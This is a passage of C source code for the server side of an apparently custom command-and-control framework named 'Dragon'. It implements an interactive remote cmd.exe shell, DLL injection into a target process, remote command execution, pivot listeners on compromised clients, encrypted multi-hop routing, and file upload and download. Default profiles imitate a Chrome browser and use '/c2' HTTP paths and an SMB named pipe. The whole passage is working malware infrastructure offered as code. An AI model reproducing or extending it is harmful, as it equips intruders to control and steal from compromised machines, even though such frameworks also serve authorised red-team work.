                printf("[DOWNLOAD] File saved: %s (%llu byte)\n",
                    xfer_client->xfer_dl_local,
                    (unsigned long long)xfer_client->xfer_dl_bytes);

                {
                    char *dl_id = xfer_client->id ? xfer_client->id : "unknown";
                    char ev[768];
                    snprintf(ev, sizeof(ev),
                             "download_complete:%s:%s:%llu",
                             dl_id, xfer_client->xfer_dl_local,
                             (unsigned long long)xfer_client->xfer_dl_bytes);
                    ctrl_push_event(ev);
                }

                xfer_client->xfer_dl_bytes = 0;
                printf("\nDragon: ");
                fflush(stdout);
            }
        }
        next_iter: ;
    }
    disconnected:
    /* flush any pending response buffer before disconnect */
    if (resp_buf && resp_used > 0) {
        resp_buf[resp_used] = '\0';
        char *src_id = (resp_target_id[0] != '\0')
                       ? resp_target_id
                       : (client->id ? client->id : "unknown");
        size_t ev_len = 16 + ID_LEN + resp_used + 2;
        char *ev = malloc(ev_len);
        if (ev) {
            snprintf(ev, ev_len, "command_output:%s:%s", src_id, resp_buf);
            ctrl_push_event(ev);
            free(ev);
        }
    }
    free(resp_buf);
    while (client->in_shell) sleep(1);

    /* push disconnect event before cleaning up */
    if (client->id) {
        char ev[256];
        snprintf(ev, sizeof(ev), "session_lost:%s", client->id);
        ctrl_push_event(ev);
    }

    pthread_mutex_lock(&clients_collection_mutex);
    /* mark the client itself as dead first */
    client->status = "dead";
    /* cascade: mark all sub-clients on this connection as dead and
     * push session_lost events so the GUI updates */
    for (int i = 0; i < MAX_CLIENTS; ++i) {
        if (clients[i] && clients[i] != client
            && clients[i]->conn == client->conn) {
            if (clients[i]->id) {
                char child_ev[256];
                snprintf(child_ev, sizeof(child_ev), "session_lost:%s",
                         clients[i]->id);
                ctrl_push_event(child_ev);
            }
            registry_remove_all_for_client(i);
            clients[i]->status = "dead";
            clients[i]->conn = NULL;  /* prevent use of closed connection */
        }
    }
    pthread_mutex_unlock(&clients_collection_mutex);

    /* close connection (may already be NULL if listener_thread forced a reconnect) */
    if (client->conn && client->trans)
        client->trans->close(client->conn);
    client->conn = NULL;

    /* Remove client from clients[] array and do resource cleanup
     * BEFORE releasing occupied, so add_client() won't double-free. */
    for (int i = 0; i < MAX_CLIENTS; i++) {
        if (clients[i] == client) {
            registry_remove_all_for_client(i);
            break;
        }
    }
    free_remote_listeners(client->remote_listeners);
    client->remote_listeners = NULL;
    if (client->xfer_dl_fp) {
        fclose(client->xfer_dl_fp);
        client->xfer_dl_fp = NULL;
    }

    pthread_mutex_lock(&clients_collection_mutex);
    for (int i = 0; i < MAX_CLIENTS; ++i) {
        if (clients[i] == client) {
            clients[i] = NULL;
            break;
        }
    }
    pthread_mutex_unlock(&clients_collection_mutex);

    /* Clear ls->client and release occupied so the listener can
     * accept a reconnecting client. The old CLIENT is already out
     * of clients[] so add_client() won't touch it. */
    pthread_mutex_lock(&list_mutex);
    {
        ListeningSocket *lsc = head_listeners;
        while (lsc) {
            if (lsc->client == client)
                lsc->client = NULL;
            lsc = lsc->next;
        }
    }
    pthread_mutex_unlock(&list_mutex);

    if (ls->thread_done) {
        free(ls);
    } else {
        /* Only release occupied if we are still the current client.
         * If listener_thread already did a reconnection handoff,
         * ls->client is the NEW client — don't touch it. */
        if (ls->client == client || ls->client == NULL)
            ls->occupied = 0;
    }

    free(client->id);
    free(client);
    return NULL;
}


/* =========================================================================
 * chunk_and_send
 *
 * Splits a buffer into packet-sized chunks and sends each one.
 * For level > 1, encrypts payload with sub-client keys first.
 * Used for shell data (0x05). Locks client->crypto_mu per send.
 * ====================================================================== */
static int chunk_and_send(CLIENT *client, const char *buf,
                           size_t len, int level, const char *id)
{
    PACKET_DRAGON pkt;
    memset(&pkt, 0, sizeof pkt);
    strcpy(pkt.opCode, "0x05");

    CLIENT *sub = NULL;
    if (level > 1) {
        sub = return_client_by_id(id);
        if (!sub) {
            printf("[ERROR] Sub-client %s not found\n", id);
            return -1;
        }
    }

    while (len) {
        size_t max_clear = (level > 1)
                     ? sizeof(pkt.payload) - TAG_LEN - CTR_HDR
                     : sizeof(pkt.payload);
        uint16_t chunk = (uint16_t)((len > max_clear) ? max_clear : len);
        memcpy(pkt.payload, buf, chunk);
        pkt.payload_size = chunk;
        pkt.target_level = level;
        strncpy(pkt.target_id, id, ID_LEN - 1);

        if (level > 1) {
            uint16_t blob_len = 0;
            uint8_t tmp_chunk[PLAINTEXT_SIZE];
            memcpy(tmp_chunk, pkt.payload, chunk);
            if (dragon_encryption_blob(sub->key_tx, sub->iv_tx,
                                        &sub->shell_ctr64_tx,
                                        tmp_chunk, chunk,
                                        (uint8_t*)pkt.payload,
                                        &blob_len) != 0) {
                printf("[ERROR] encrypt shell chunk\n");
                return -1;
            }
            pkt.payload_size = blob_len;
        }

        pthread_mutex_lock(&client->crypto_mu);
        int sr = send_packet(client->conn, client->trans,
                             client->key_tx, client->iv_tx, &client->tx_ctr, client->ck_tx,
                             &client->tx_epoch, &pkt);
        pthread_mutex_unlock(&client->crypto_mu);
        if (sr != 0) {
            perror("send_packet shell");
            return -1;
        }
        len -= chunk;
        buf += chunk;
    }
    return 0;
}

/* =========================================================================
 * interactive_shell [LEGACY]
 *
 * Opens interactive shell with a client. Sends 0x03 to start cmd.exe,
 * reads operator input, sends as 0x05, receives output from shell queue.
 * Uses raw terminal mode. SIGINT sends Ctrl+C to client instead of
 * killing server. Must be fixed in future.
 * ====================================================================== */
void interactive_shell(int port, int level, const char *target_id) {
    pthread_mutex_lock(&list_mutex);
    ListeningSocket *ls = head_listeners;
    while (ls && !(ls->port == port && ls->occupied && ls->client))
        ls = ls->next;
    pthread_mutex_unlock(&list_mutex);

    if (!ls) {
        cmd_printf("[-] No active client on port %d\n", port);
        return;
    }
    CLIENT *client = ls->client;
    client->in_shell = 1;

    /* Invia SHELL_START (0x03) */
    PACKET_DRAGON start = {0};
    strcpy(start.opCode, "0x03");
    start.payload_size = 0;
    start.target_level = level;
    strncpy(start.target_id, target_id, ID_LEN - 1);

    CLIENT *sub = NULL;
    if (level > 1) {
        sub = return_client_by_id(target_id);
        if (!sub) {
            cmd_printf("[ERROR] Sub-client %s not found\n", target_id);
            client->in_shell = 0;
            return;
        }
        sub->shell_ctr64_rx = 0;
        sub->shell_ctr64_tx = 0;
        uint16_t blob_len = 0;
        if (dragon_encryption_blob(sub->key_tx, sub->iv_tx,
                                    &sub->tx_ctr,
                                    (uint8_t*)start.payload, 0,
                                    (uint8_t*)start.payload,
                                    &blob_len) != 0) {
            cmd_printf("[ERROR] Encrypt 0x03 failed\n");
            client->in_shell = 0;
            return;
        }
        start.payload_size = blob_len;
    }
    pthread_mutex_lock(&client->crypto_mu);
    int sr_start = send_packet(ls->client->conn, ls->client->trans,
                             ls->client->key_tx, ls->client->iv_tx, &ls->client->tx_ctr, ls->client->ck_tx,
                             &ls->client->tx_epoch, &start);
    pthread_mutex_unlock(&client->crypto_mu);
    if (sr_start != 0) {
        perror("send SHELL_START");
        client->in_shell = 0;
        return;
    }

    void (*old_hdl)(int) = signal(SIGINT, shell_handle_sigint);
    shell_got_sigint = 0;

    char *line = NULL;
    PACKET_DRAGON pkt;

    while (1) {
        fflush(stdout);
        if (shell_got_sigint) { shell_got_sigint = 0; break; }

        line = readline("");
        if (line == NULL) break;

        size_t n = strlen(line);
        while (n > 0 && (line[n-1] == '\n' || line[n-1] == '\r'))
            line[--n] = '\0';

        if (n == 0) { free(line); line = NULL; continue; }

        if (strcmp(line, "exit") == 0) {
            const char exit_cmd[] = "exit\r\n";
            chunk_and_send(ls->client, exit_cmd,
                           sizeof(exit_cmd) - 1, level, target_id);
            free(line);
            break;
        }
        line[n]   = '\r';
        line[n+1] = '\n';
        line[n+2] = '\0';

        if (chunk_and_send(ls->client, line, strlen(line),
                           level, target_id) != 0) {
            perror("send shell data");
            free(line);
            break;
        }
        free(line);
        line = NULL;

        while (1) {
            PACKET_DRAGON pkt;
            if (shell_q_pop(&client->shell_q, &pkt, 200) != 0)
                break;  /* timeout 200ms, torna a readline */

            if (strcmp(pkt.opCode, "0x05") != 0) continue;

            decrypt_inner_payload_if_needed(&pkt);
            print_filtered_output(pkt.payload, pkt.payload_size,
                                pkt.target_level,
                                return_client_by_id(pkt.target_id));
            fflush(stdout);
        }
    }

cleanup:
    PACKET_DRAGON endpkt = {0};
    strcpy(endpkt.opCode, "0x06");
    endpkt.payload_size = 0;
    endpkt.target_level = level;
    strncpy(endpkt.target_id, target_id, ID_LEN - 1);
    if (level > 1) {
        CLIENT *s = return_client_by_id(target_id);
        if (s) {
            uint16_t blob_len = 0;
            if (dragon_encryption_blob(s->key_tx, s->iv_tx,
                                        &s->tx_ctr,
                                        (uint8_t*)endpkt.payload, 0,
                                        (uint8_t*)endpkt.payload,
                                        &blob_len) == 0)
                endpkt.payload_size = blob_len;
        }
    }
    pthread_mutex_lock(&client->crypto_mu);
    send_packet(ls->client->conn, ls->client->trans,
                             ls->client->key_tx, ls->client->iv_tx, &ls->client->tx_ctr, ls->client->ck_tx,
                             &ls->client->tx_epoch, &endpkt);
    pthread_mutex_unlock(&client->crypto_mu);

    client->in_shell = 0;
    puts("\n[+] Shell closed");
    signal(SIGINT, old_hdl);
}

/* =========================================================================
 * DLL injection
 * ====================================================================== */

/* =========================================================================
 * send_dll_to_client  [LEGACY]
 *
 * Sends a DLL to a client for injection. Uses opcodes 0x07/0x08/0x09.
 * Replaced by send_exec_memory. Kept for future use.
 * ====================================================================== */
void send_dll_to_client(int port, int pid, const char *dll_path,
                         int level) {
    pthread_mutex_lock(&list_mutex);
    ListeningSocket *ls = head_listeners;
    while (ls && !(ls->port == port && ls->occupied && ls->client))
        ls = ls->next;
    pthread_mutex_unlock(&list_mutex);

    if (!ls) { cmd_printf("[-] No active client on port %d\n", port); return; }
    CLIENT *nexthop   = ls->client;
    const char *target_id = nexthop->id;
    CLIENT *dst = NULL;
    if (level > 1) {
        dst = return_client_by_id(target_id);
        if (!dst) {
            cmd_printf("[ERROR] Target not found: %s\n", target_id); return;
        }
    }

    PACKET_DRAGON pkt = {0};
    snprintf(pkt.opCode,   sizeof pkt.opCode,   "0x07");
    snprintf(pkt.payload,  sizeof pkt.payload,  "%d:%s", pid, dll_path);
    pkt.payload_size = (uint16_t)strlen(pkt.payload);
    pkt.target_level = level;
    strncpy(pkt.target_id, ls->client->id, ID_LEN - 1);
    if (level > 1) {
        uint16_t blob_len;
        uint8_t tmp_pay[PLAINTEXT_SIZE];
        memcpy(tmp_pay, pkt.payload, pkt.payload_size);
        if (dragon_encryption_blob(dst->key_tx, dst->iv_tx,
                                    &dst->tx_ctr,
                                    tmp_pay,
                                    pkt.payload_size,
                                    (uint8_t*)pkt.payload,
                                    &blob_len) != 0) {
            cmd_printf("[ERROR] Encrypt 0x07 failed\n"); return;
        }
        pkt.payload_size = blob_len;
    }
    if (send_packet(nexthop->conn, nexthop->trans,
                             nexthop->key_tx, nexthop->iv_tx, &nexthop->tx_ctr, nexthop->ck_tx,
                             &nexthop->tx_epoch, &pkt) != 0) {
        perror("send 0x07"); return;
    }

    FILE *f = fopen(dll_path, "rb");
    if (!f) { cmd_printf("[-] DLL not found: %s\n", dll_path); return; }
    fseek(f, 0, SEEK_END);
    size_t dll_size = ftell(f);
    rewind(f);
    char *dll_buf = malloc(dll_size);
    fread(dll_buf, 1, dll_size, f);
    fclose(f);

    memset(&pkt, 0, sizeof pkt);
    snprintf(pkt.opCode,  sizeof pkt.opCode,  "0x08");
    snprintf(pkt.payload, sizeof pkt.payload, "%zu", dll_size);
    pkt.payload_size = (uint16_t)strlen(pkt.payload);
    if (level > 1) {
        uint16_t blob_len;
        uint8_t tmp_buf[PLAINTEXT_SIZE];
        memcpy(tmp_buf, pkt.payload, pkt.payload_size);
        dragon_encryption_blob(dst->key_tx, dst->iv_tx, &dst->tx_ctr,
                                tmp_buf, pkt.payload_size,
                                (uint8_t*)pkt.payload, &blob_len);
        pkt.payload_size = blob_len;
    }
    send_packet(nexthop->conn, nexthop->trans,
                             nexthop->key_tx, nexthop->iv_tx, &nexthop->tx_ctr, nexthop->ck_tx,
                             &nexthop->tx_epoch, &pkt);

    size_t sent = 0;
    while (sent < dll_size) {
        size_t chunk = dll_size - sent > sizeof(pkt.payload)
                     ? sizeof(pkt.payload) : dll_size - sent;
        memset(&pkt, 0, sizeof pkt);
        snprintf(pkt.opCode, sizeof pkt.opCode, "0x09");
        memcpy(pkt.payload, dll_buf + sent, chunk);
        pkt.payload_size = (uint16_t)chunk;
        if (level > 1) {
            uint16_t blob_len;
            uint8_t tmp_blob[PLAINTEXT_SIZE];
            memcpy(tmp_blob, pkt.payload, pkt.payload_size);
            dragon_encryption_blob(dst->key_tx, dst->iv_tx,
                                    &dst->tx_ctr,
                                    tmp_blob,
                                    pkt.payload_size,
                                    (uint8_t*)pkt.payload, &blob_len);
            pkt.payload_size = blob_len;
        }
        if (send_packet(nexthop->conn, nexthop->trans,
                             nexthop->key_tx, nexthop->iv_tx, &nexthop->tx_ctr, nexthop->ck_tx,
                             &nexthop->tx_epoch, &pkt) != 0) {
            perror("send 0x09"); break;
        }
        sent += chunk;
    }
    free(dll_buf);
    cmd_printf("[DLL] Sent '%s' to client (PID %d)\n", dll_path, pid);
}

/* =========================================================================
 * listener_thread
 *
 * Runs one listening socket. Accepts connections and spawns
 * handle_connection for each client. Runs until active=0.
 * ====================================================================== */
void *listener_thread(void *arg) {
    ListeningSocket *ls = (ListeningSocket *)arg;
    while (ls->active) {
        struct sockaddr_in client_addr;
        transport_conn_t *conn = ls->trans->accept(ls->handle,
                                                    &client_addr);
        if (!conn) {
            if (!ls->active) break;
            perror("accept failed");
            continue;
        }
        if (ls->occupied) {
            /* Reconnection: force-close the old client so its
             * handle_connection thread reaches disconnected: and
             * cleans up asynchronously. Accept the new connection. */
            printf("Port %d: reconnection — closing old session\n", ls->port);
            CLIENT *old = ls->client;
            if (old) {
                if (old->conn && old->trans)
                    old->trans->close(old->conn);
                old->conn   = NULL;   /* prevent double-close in cleanup */
                old->status = "dead";
            }
            ls->client   = NULL;
            ls->occupied = 0;
        }
        ls->occupied = 1;
        printf("Port %d accepted %s:%d\n", ls->port,
               inet_ntoa(client_addr.sin_addr),
               ntohs(client_addr.sin_port));

        CLIENT *new_client = malloc(sizeof(CLIENT));
        memset(new_client, 0, sizeof(CLIENT));
        if (!new_client) {
            perror("malloc client");
            ls->trans->close(conn);
            ls->occupied = 0;
            continue;
        }
        new_client->conn    = conn;
        new_client->trans   = ls->trans;
        new_client->address = client_addr;
        new_client->level   = 1;
        strncpy(new_client->father, "server", ID_LEN-1);
        new_client->father[ID_LEN-1] = '\0';
        new_client->child[0]   = '\0';
        new_client->status     = "active";
        new_client->test       = "NEW";
        new_client->last_beacon= time(NULL);
        new_client->id         = NULL;
        strncpy(new_client->listener_name, ls->name, sizeof(new_client->listener_name) - 1);
        new_client->listener_name[sizeof(new_client->listener_name) - 1] = '\0';
        new_client->listener_port = ls->port;
        /* L1: real transport = listener transport */
        snprintf(new_client->real_transport, sizeof(new_client->real_transport),
                 "%s", ls->trans->name ? ls->trans->name : "N/A");
        new_client->shell_pkt_ready = 0;
        pthread_mutex_init(&new_client->shell_pkt_mu, NULL);
        pthread_cond_init(&new_client->shell_pkt_cond, NULL);
        pthread_mutex_init(&new_client->crypto_mu, NULL);
        shell_q_init(&new_client->shell_q);

        ls->client = new_client;
        add_client(new_client);

        ConnectionData *connData = malloc(sizeof(ConnectionData));
        if (!connData) {
            perror("malloc connData");
            ls->trans->close(conn);
            free(new_client);
            ls->occupied = 0;
            continue;
        }
        connData->client   = new_client;
        connData->listener = ls;

        pthread_t handler_thread;
        if (pthread_create(&handler_thread, NULL,
                           handle_connection, connData) != 0) {
            perror("pthread_create");
            ls->trans->close(conn);
            free(new_client);
            free(connData);
            ls->occupied = 0;
            continue;
        }
        pthread_detach(handler_thread);
    }
    printf("Listener thread port %d exiting\n", ls->port);
    if (ls->occupied) {
        /* handle_connection is still running with a reference to ls.
           Mark thread as done; handle_connection will free ls on exit. */
        ls->thread_done = 1;
    } else {
        free(ls);
    }
    return NULL;
}

static void profile_set_defaults(malleable_profile_t *p)
{
    memset(p, 0, sizeof(*p));
    p->beacon_interval_s = 20;
    p->jitter_pct = 20;
    p->reconnect_delay_ms = 5000;
    p->dns_poll_ms = 3000;
    strncpy(p->http_user_agent,
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
            "AppleWebKit/537.36 (KHTML, like Gecko) "
            "Chrome/120.0.0.0 Safari/537.36",
            MP_USER_AGENT_MAX - 1);
    strncpy(p->http_content_type, "application/octet-stream",
            MP_CONTENT_TYPE_MAX - 1);
    strncpy(p->http_path_data, "/c2", MP_PATH_MAX - 1);
    strncpy(p->http_path_hs, "/c2/hs", MP_PATH_MAX - 1);
    strncpy(p->smb_pipe_name, "dragon_pipe", MP_PIPE_NAME_MAX - 1);
}

/* =========================================================================
 * start / stop / list listeners
 * ====================================================================== */

/* =========================================================================
 * start_listen_on_port
 *
 * Creates a listener on the given port and protocol.
 * Spawns listener_thread. Returns 0 on success, -1 on failure.
 * ====================================================================== */
int start_listen_on_port(const char *name, const char *proto, int port, const malleable_profile_t *prof) {
    if (registry_name_exists(name)) {
        cmd_printf("[!] Listener name \"%s\" already exists\n", name);
        return -1;
    }
    transport_t *trans = transport_get(proto);
    if (!trans) {
        cmd_printf("Unknown transport: %s\n", proto);
        return -1;
    }
    int handle = trans->listen(port);
    if (handle < 0) {
        cmd_printf("[%s] listen failed on port %d\n",
                trans->name, port);
        return -1;
    }
    ListeningSocket *ls = malloc(sizeof(ListeningSocket));
    if (!ls) {
        perror("malloc ls");
        trans->close_listener(handle);
        return -1;
    }
    ls->trans    = trans;
    ls->handle   = handle;
    ls->port     = port;
    snprintf(ls->name, sizeof(ls->name), "%s", name);
    ls->active      = 1;
    ls->occupied    = 0;
    ls->thread_done = 0;
    ls->next        = NULL;
    ls->client      = NULL;

    if (prof)
        memcpy(&ls->profile, prof, sizeof ls->profile);
    else
        profile_set_defaults(&ls->profile);

    if (pthread_create(&ls->thread, NULL, listener_thread, ls) != 0) {
        perror("pthread_create");
        trans->close_listener(handle);
        free(ls);
        return -1;
    }
    pthread_detach(ls->thread);

    pthread_mutex_lock(&list_mutex);
    ls->next       = head_listeners;
    head_listeners = ls;
    pthread_mutex_unlock(&list_mutex);

    cmd_printf("Started listening on port %d using %s\n", port, trans->name);
    registry_add_listener(name, port, proto, -1, NULL, prof);
    return 0;
}

/* =========================================================================
 * stop_listen_on_port
 *
 * Stops the listener on the given port. Closes the socket and removes
 * it from the list.
 * ====================================================================== */
int stop_listen_on_port(const char *name) {
    pthread_mutex_lock(&list_mutex);
    ListeningSocket **curr = &head_listeners;
    while (*curr) {
        ListeningSocket *ls = *curr;
        if (strcmp(ls->name, name) == 0) {
            ls->active = 0;
            int stopped_port = ls->port;
            if (ls->trans && ls->trans->close_listener)
                ls->trans->close_listener(ls->handle);
            *curr = ls->next;
            cmd_printf("Stopped listener \"%s\" (port %d)\n", name, stopped_port);
            /* do NOT free(ls) here: the detached listener_thread still
               references it. The thread frees ls when it exits. */
            pthread_mutex_unlock(&list_mutex);
            registry_remove_listener(name);
            return 0;
        }
        curr = &(*curr)->next;
    }
    pthread_mutex_unlock(&list_mutex);
    cmd_printf("No listener named \"%s\"\n", name);
    return -1;
}

/* =========================================================================
 * list_listeners
 *
 * Prints all active listeners: port, protocol, connected client.
 * ====================================================================== */
void list_listeners() {
    pthread_mutex_lock(&list_mutex);
    ListeningSocket *curr = head_listeners;
    if (!curr) { cmd_printf("No active listeners.\n"); }
    while (curr) {
        cmd_printf("Port %d [%s] occupied: %s\n",
               curr->port,
               curr->trans ? curr->trans->name : "?",
               curr->occupied ? "YES" : "NO");
        curr = curr->next;
    }
    pthread_mutex_unlock(&list_mutex);
}

/* =========================================================================
 * Command helpers
 * ====================================================================== */

/* =========================================================================
 * send_command_to_client
 *
 * Sends a command (0x02) for execution. Client runs it with cmd.exe /c
 * and returns output as 0x02 packets.
 * ====================================================================== */
void send_command_to_client(int port, int level,
                             const char *target_id, char cmd[256]) {
    size_t len = strlen(cmd);
    while (len && (cmd[len-1] == '\n' || cmd[len-1] == '\r'))
        cmd[--len] = '\0';

    pthread_mutex_lock(&list_mutex);
    ListeningSocket *curr = head_listeners;
    while (curr) {
        if (curr->port == port && curr->occupied
            && curr->client != NULL) {
            CLIENT *nexthop = curr->client;
            CLIENT *dst = NULL;
            if (level > 1) {
                dst = return_client_by_id(target_id);
                if (!dst) {
                    cmd_printf("[ERROR] Unknown route to %s\n", target_id);
                    pthread_mutex_unlock(&list_mutex);
                    return;
                }
            }
            PACKET_DRAGON packet;
            memset(&packet, 0, sizeof packet);
            snprintf(packet.opCode, sizeof packet.opCode,
                     "0x%02X", OPCODE_EXEC_CMD);
            size_t max_cmd = (level > 1)
               ? sizeof(packet.payload) - TAG_LEN - 1
               : sizeof(packet.payload) - 1;
            strncpy(packet.payload, cmd, max_cmd);
            packet.payload[max_cmd] = '\0';
            packet.payload_size = (uint16_t)strlen(packet.payload);
            packet.target_level = level;
            strncpy(packet.target_id, target_id, ID_LEN - 1);

            if (level > 1) {
                uint16_t blob_len = 0;
                uint8_t tmp_cmd[PLAINTEXT_SIZE];
                memcpy(tmp_cmd, packet.payload, packet.payload_size);
                if (dragon_encryption_blob(dst->key_tx, dst->iv_tx,
                                            &dst->tx_ctr,
                                            tmp_cmd,
                                            packet.payload_size,
                                            (uint8_t*)packet.payload,
                                            &blob_len) != 0) {
                    cmd_printf("[ERROR] Payload encryption failed\n");
                    pthread_mutex_unlock(&list_mutex);
                    return;
                }
                packet.payload_size = blob_len;
            }
            if (send_packet(nexthop->conn, nexthop->trans,
                             nexthop->key_tx, nexthop->iv_tx, &nexthop->tx_ctr, nexthop->ck_tx,
                             &nexthop->tx_epoch, &packet) == 0)
                cmd_printf("[COMMAND] Sent to %s (level %d)\n",
                       target_id, level);
            else
                cmd_printf("[COMMAND] Failed to send to %s\n", target_id);
            break;
        }
        curr = curr->next;
    }
    pthread_mutex_unlock(&list_mutex);
}

/* =========================================================================
 * send_start_listener_to_client
 *
 * Sends 0x0B telling client to start a listener on the given port
 * and transport. Client spawns a listener_thread.
 * ====================================================================== */
void send_start_listener_to_client(int port, int level,
                                    const char *target_id,
                                    int listener_port,
                                    const char *transport_type,
                                    const char *listener_name) {
    if (registry_name_exists(listener_name)) {
        cmd_printf("[!] Listener name \"%s\" already exists\n", listener_name);
        return;
    }
    pthread_mutex_lock(&list_mutex);
    ListeningSocket *curr = head_listeners;
    while (curr) {
        if (curr->port == port && curr->occupied
            && curr->client != NULL) {
            CLIENT *nexthop = curr->client;
            CLIENT *dst = NULL;
            if (level > 1) {
                dst = return_client_by_id(target_id);
                if (!dst) {
                    pthread_mutex_unlock(&list_mutex); return;
                }
            }
            PACKET_DRAGON pkt = {0};
            snprintf(pkt.opCode, sizeof pkt.opCode, "0x0B");
            pkt.target_level = level;
            strncpy(pkt.target_id, target_id, ID_LEN - 1);
            int text_len = snprintf(pkt.payload, sizeof pkt.payload, "%s %d %s", transport_type, listener_port, listener_name);
            text_len += 1;
            uint16_t prof_len = 0;
            profile_serialize(&g_profile, (uint8_t *)pkt.payload + text_len, &prof_len);
            pkt.payload_size = (uint16_t)(text_len + prof_len);
            if (level > 1) {
                uint16_t blob_len = 0;
                uint8_t tmp_sl[PLAINTEXT_SIZE];
                memcpy(tmp_sl, pkt.payload, pkt.payload_size);
                if (dragon_encryption_blob(dst->key_tx, dst->iv_tx,
                                        &dst->tx_ctr,
                                        tmp_sl,
                                        pkt.payload_size,
                                        (uint8_t*)pkt.payload, &blob_len) != 0) {
                    pthread_mutex_unlock(&list_mutex);
                    return;
                }
                pkt.payload_size = blob_len;
            }
            if (send_packet(nexthop->conn, nexthop->trans, nexthop->key_tx, nexthop->iv_tx, &nexthop->tx_ctr, nexthop->ck_tx, &nexthop->tx_epoch, &pkt) == 0) {
                cmd_printf("[INFO] 0x0B sent -> %s (name=%s), waiting for ACK\n", target_id, listener_name);
            } else
                cmd_printf("[ERROR] Failed start listener -> %s\n", target_id);
            break;
        }
        curr = curr->next;
    }
    pthread_mutex_unlock(&list_mutex);
}

/* =========================================================================
 * send_stop_listener_to_client
 *
 * Sends 0x0C telling client to stop the listener on the given port.
 * ====================================================================== */
void send_stop_listener_to_client(int port, int level,
                                   const char *target_id,
                                   const char *listener_name) {
    pthread_mutex_lock(&list_mutex);
    ListeningSocket *curr = head_listeners;
    while (curr) {
        if (curr->port == port && curr->occupied
            && curr->client != NULL) {
            CLIENT *nexthop = curr->client;
            CLIENT *dst = NULL;
            if (level > 1) {
                dst = return_client_by_id(target_id);
                if (!dst) {
                    pthread_mutex_unlock(&list_mutex); return;
                }
            }
            PACKET_DRAGON pkt = {0};
            snprintf(pkt.opCode, sizeof pkt.opCode, "0x0C");
            pkt.target_level = level;
            strncpy(pkt.target_id, target_id, ID_LEN - 1);
            snprintf(pkt.payload, sizeof pkt.payload - TAG_LEN,
                     "%s", listener_name);
            pkt.payload_size = (uint16_t)strlen(pkt.payload);
            if (level > 1) {
                uint16_t blob_len = 0;
                uint8_t tmp_stl[PLAINTEXT_SIZE];
                memcpy(tmp_stl, pkt.payload, pkt.payload_size);
                if (dragon_encryption_blob(dst->key_tx, dst->iv_tx,
                                        &dst->tx_ctr,
                                        tmp_stl,
                                        pkt.payload_size,
                                        (uint8_t*)pkt.payload, &blob_len) != 0) {
                    pthread_mutex_unlock(&list_mutex);
                    return;
                }
                pkt.payload_size = blob_len;
            }
            if (send_packet(nexthop->conn, nexthop->trans, nexthop->key_tx, nexthop->iv_tx, &nexthop->tx_ctr, nexthop->ck_tx, &nexthop->tx_epoch, &pkt) == 0) {
                cmd_printf("[INFO] Stop listener \"%s\" -> %s\n",
                       listener_name, target_id);
                CLIENT *target = (level > 1 && dst) ? dst : nexthop;
                RemoteListener **pp = &target->remote_listeners;
                while (*pp) {
                    if (strcmp((*pp)->name, listener_name) == 0) {
                        RemoteListener *dead = *pp;
                        *pp = dead->next;
                        free(dead);
                        break;
                    }
                    pp = &(*pp)->next;
                }
                registry_remove_listener(listener_name);
            } else
                cmd_printf("[ERROR] Failed stop listener -> %s\n", target_id);
            break;
        }
        curr = curr->next;
    }
    pthread_mutex_unlock(&list_mutex);
}

/* =========================================================================
 * file_send_packet
 *
 * Builds and sends one packet with the given opcode and payload.
 * For level > 1, adds inner encryption with sub-client keys.
 * Used by upload, download, and execmem functions.
 * Returns 0 on success, -1 on failure.
 * ====================================================================== */
static int file_send_packet(CLIENT *nexthop, CLIENT *dst, int level, const char *target_id, const char *opcode, const void *payload_data, size_t payload_len) {
    if (!nexthop || !nexthop->conn || !nexthop->trans) {
        fprintf(stderr, "[file_send_packet] NULL nexthop/conn/trans for %s\n",
                target_id ? target_id : "?");
        return -1;
    }
    PACKET_DRAGON p = {0};
    strncpy(p.opCode, opcode, 5);
    p.target_level = level;
    strncpy(p.target_id, target_id, ID_LEN - 1);
    size_t max_clear = (level > 1 && dst)
                 ? sizeof(p.payload) - TAG_LEN - CTR_HDR
                 : sizeof(p.payload);
    if(payload_len > max_clear) {
        return -1;
    }
    memcpy(p.payload, payload_data, payload_len);
    p.payload_size = (uint16_t)payload_len;
    if(level > 1 && dst) {
        uint16_t bl = 0;
        uint8_t tmp_fsp[PLAINTEXT_SIZE];
        memcpy(tmp_fsp, p.payload, p.payload_size);
        if(dragon_encryption_blob(dst->key_tx, dst->iv_tx, &dst->tx_ctr, tmp_fsp, p.payload_size, (uint8_t*)p.payload, &bl) != 0) {
            return -1;
        }
        p.payload_size = bl;
    }
    return send_packet(nexthop->conn, nexthop->trans, nexthop->key_tx, nexthop->iv_tx, &nexthop->tx_ctr, nexthop->ck_tx, &nexthop->tx_epoch, &p);
}

/* =========================================================================
 * send_file_to_client (UPLOAD: server -> client)
 *
 * Sends a local file to the client. Protocol:
 *   0x17 -> start (file size + remote path)
 *   0x18 -> data chunks × N
 *   0x19 -> end
 * Client writes file to disk and sends 0x1A ACK.
 * ====================================================================== */
void send_file_to_client(int port, int level, const char *target_id, const char *local_path, const char *remote_path) {
    pthread_mutex_lock(&list_mutex);
    ListeningSocket *ls = head_listeners;
    while(ls && !(ls->port == port && ls->occupied && ls->client)) {
        ls = ls->next;
    }
    pthread_mutex_unlock(&list_mutex);
    if(!ls) {
        cmd_printf("[-] No client found on port %d\n", port);
        return;
    }
    CLIENT *nexthop = ls->client;
    CLIENT *dst = NULL;
    if(level > 1) {
        dst = return_client_by_id(target_id);
        if(!dst) {
            cmd_printf("[-] No client %s found\n", target_id);
            return;
        }
    }
    cmd_printf("localpath %s\n", local_path);
    FILE *fp = fopen(local_path, "rb");
    if(!fp) {
        perror("[ERROR] fopen");
        return;
    }
    fseek(fp, 0, SEEK_END);
    uint64_t total_size = (uint64_t)ftell(fp);
    rewind(fp);

    /* 0x17: START */
    uint8_t start_payload[8 + 512] = {0};
    memcpy(start_payload, &total_size, 8);
    size_t pathlen = strlen(remote_path);
    if(pathlen > 511) pathlen = 511;
    memcpy(start_payload + 8, remote_path, pathlen);

    if(file_send_packet(nexthop, dst, level, target_id, "0x17", start_payload, 8 + pathlen) != 0) {
        cmd_printf("[ERROR] Send START failed\n");
        goto done;
    } 
    cmd_printf("[UPLOAD] Start: %s -> %s (%llu byte)\n", local_path, remote_path, (unsigned long long)total_size);
    /* 0x18: CHUNK × N */
    uint8_t  chunk_buf[4 + FILE_CHUNK_SIZE];
    uint32_t chunk_idx = 0;
    size_t   n;

    while((n = fread(chunk_buf + 4, 1, FILE_CHUNK_SIZE, fp)) > 0) {
        uint32_t idx_le = chunk_idx;
        memcpy(chunk_buf, &idx_le, 4);
